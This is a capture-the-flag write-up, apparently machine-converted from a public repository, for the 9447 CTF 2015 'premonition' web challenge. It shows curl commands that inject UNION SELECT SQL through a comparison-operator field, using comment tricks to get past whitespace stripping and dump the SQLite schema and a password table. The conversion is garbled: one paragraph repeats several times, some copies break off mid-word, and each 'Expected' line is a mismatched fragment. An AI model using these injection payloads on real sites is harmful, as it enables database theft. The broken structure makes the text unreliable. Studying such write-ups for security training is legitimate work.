# web140 premonition

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DCC4A317E94987C4`
> Repository: pwning/public-writeup
> Original path: 9447ctf2015/web140-premonition/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/9447ctf2015/web140-premonition/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 9447 CTF 2015
**Difficulty:** 

## Description

The web page has a form to search through a database of test scores. You control which field is searched, what it is searched for, and the comparison operator. The comparision operator was an obvious first choice for a SQL injection attack. If you test the comparision operator with invalid operators, there is an error message indicating that the user running the script is *sqliteadmin*. Additionally, further testing showed that all whitespace characters are removed from the provided comparison operator. The resulting queries to list table names and structures: Now we can list all of the records in the *s3ekr17_passwords* table: After concatenating all of the password fields, you get the flag

## Concept

The web page has a form to search through a database of test scores. You control which field is searched, what it is searched for, and the comparison operator. The comparision operator was an obvious first choice for a SQL injection attack. If you test the comparision operator with invalid operators, there is an error message indicating that the user running the script is *sqliteadmin*. Additionally, further testing showed that all whitespace characters are removed from the provided comparison operator. The resulting queries to list table names and structures: Now we can list all of the records in the *s3ekr17_passwords* table: After concatenating all of the password fields, you get the flag

## Objective

Reproduce the documented solution for web140 premonition and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl

## Phases

### exploitation: Solution

The web page has a form to search through a database of test scores. You control which field is searched, what it is searched for, and the comparison operator. The comparision operator was an obvious first choice for a SQL injection attack. If you test the comparision operator with invalid operators, there is an error message indicating that the user running the script is *sqliteadmin*. Additionally, further testing showed that all whitespace characters are removed from the provided comparison o

```bash
curl -d 'score=92' -d 'ineq=is/**/null/**/union/**/select/**/name,sql,3,4/**/from/**/sqlite_master/**/where/**/' http://premonition-p8l05mpz.9447.plumbing:9447/score
[["s3ekr17_passwords", "CREATE TABLE s3ekr17_passwords(\n\tuserid real,\n\tpassword text\n)", 3, 4], ["students", "CREATE TABLE students(\n\tuserid real,\n\tfirstname text,\n\tlastname text,\n\tscore real,\n\tteacher real,\n\tclass text,\n\tdate_birth date,\n\tdate_death date\n)", 3, 4]]
```

**Expected:** showed that all whitespace characters are removed from the provided comparison operator.

### exploitation: Solution (command 2)

The web page has a form to search through a database of test scores. You control which field is searched, what it is searched for, and the comparison operator. The comparision operator was an obvious first choice for a SQL injection attack. If you test the comparision operator with invalid operators, there is an error message indicating that the user running the script is *sqliteadmin*. Additionally, further testing showed that all whitespace characters are removed from the provided comparison o

```bash
curl -d 'score=92' -d 'ineq=is/**/null/**/union/**/select/**/userid,password,3,4/**/from/**/s3ekr17_passwords/**/where/**/' http://premonition-p8l05mpz.9447.plumbing:9447/score
[[0.0, "9", 3, 4], [1.0, "4", 3, 4], [2.0, "4", 3, 4], [3.0, "7", 3, 4], [4.0, "{", 3, 4], [5.0, "u", 3, 4], [6.0, "S", 3, 4], [7.0, "e", 3, 4], [8.0, "r", 3, 4], [9.0, "A", 3, 4], [10.0, "g", 3, 4], [11.0, "e", 3, 4], [12.0, "n", 3, 4], [13.0, "T", 3, 4], [14.0, "s", 3, 4], [15.0, "_", 3, 4], [16.0, "a", 3, 4], [17.0, "N", 3, 4], [18.0, "d", 3, 4], [19.0, "_", 3, 4], [20.0, "s", 3, 4], [21.0, "p", 3, 4], [22.0, "a", 3, 4], [23.0, "C", 3, 4], [24.0, "e", 3, 4], [25.0, "s", 3, 4], [26.0, "_", 3, 4], [27.0, "a", 3, 4], [28.0, "R", 3, 4], [29.0, "e", 3, 4], [30.0, "_", 3, 4], [31.0, "p", 3, 4], [32.0, "e", 3, 4], [33.0, "a", 3, 4], [34.0, "s", 3, 4], [35.0, "A", 3, 4], [36.0, "n", 3, 4], [37.0, "t", 3, 4], [38.0, "_", 3, 4], [39.0, "R", 3, 4], [40.0, "a", 3, 4], [41.0, "c", 3, 4], [42.0, "E", 3, 4], [43.0, "s", 3, 4], [44.0, "}", 3, 4]]
```

**Expected:** showed that all whitespace characters are removed from the provided comparison operator.

### exploitation: Solution (command 3)

The web page has a form to search through a database of test scores. You control which field is searched, what it is searched for, and the comparison operator. The comparision operator was an obvious first choice for a SQL injection attack. If you test the comparision operator with invalid operators, there is an error message indicating that the user running the script is *sqliteadmin*. Additionally, further testing showed that all whitespace characters are removed from the provided comparison o

Documented artifact:
<REDACTED_FLAG>

**Expected:** showed that all whitespace characters are removed from the provided comparison operator.

## Source

- Repository: `pwning/public-writeup`
- Path: `9447ctf2015/web140-premonition/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/9447ctf2015/web140-premonition/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
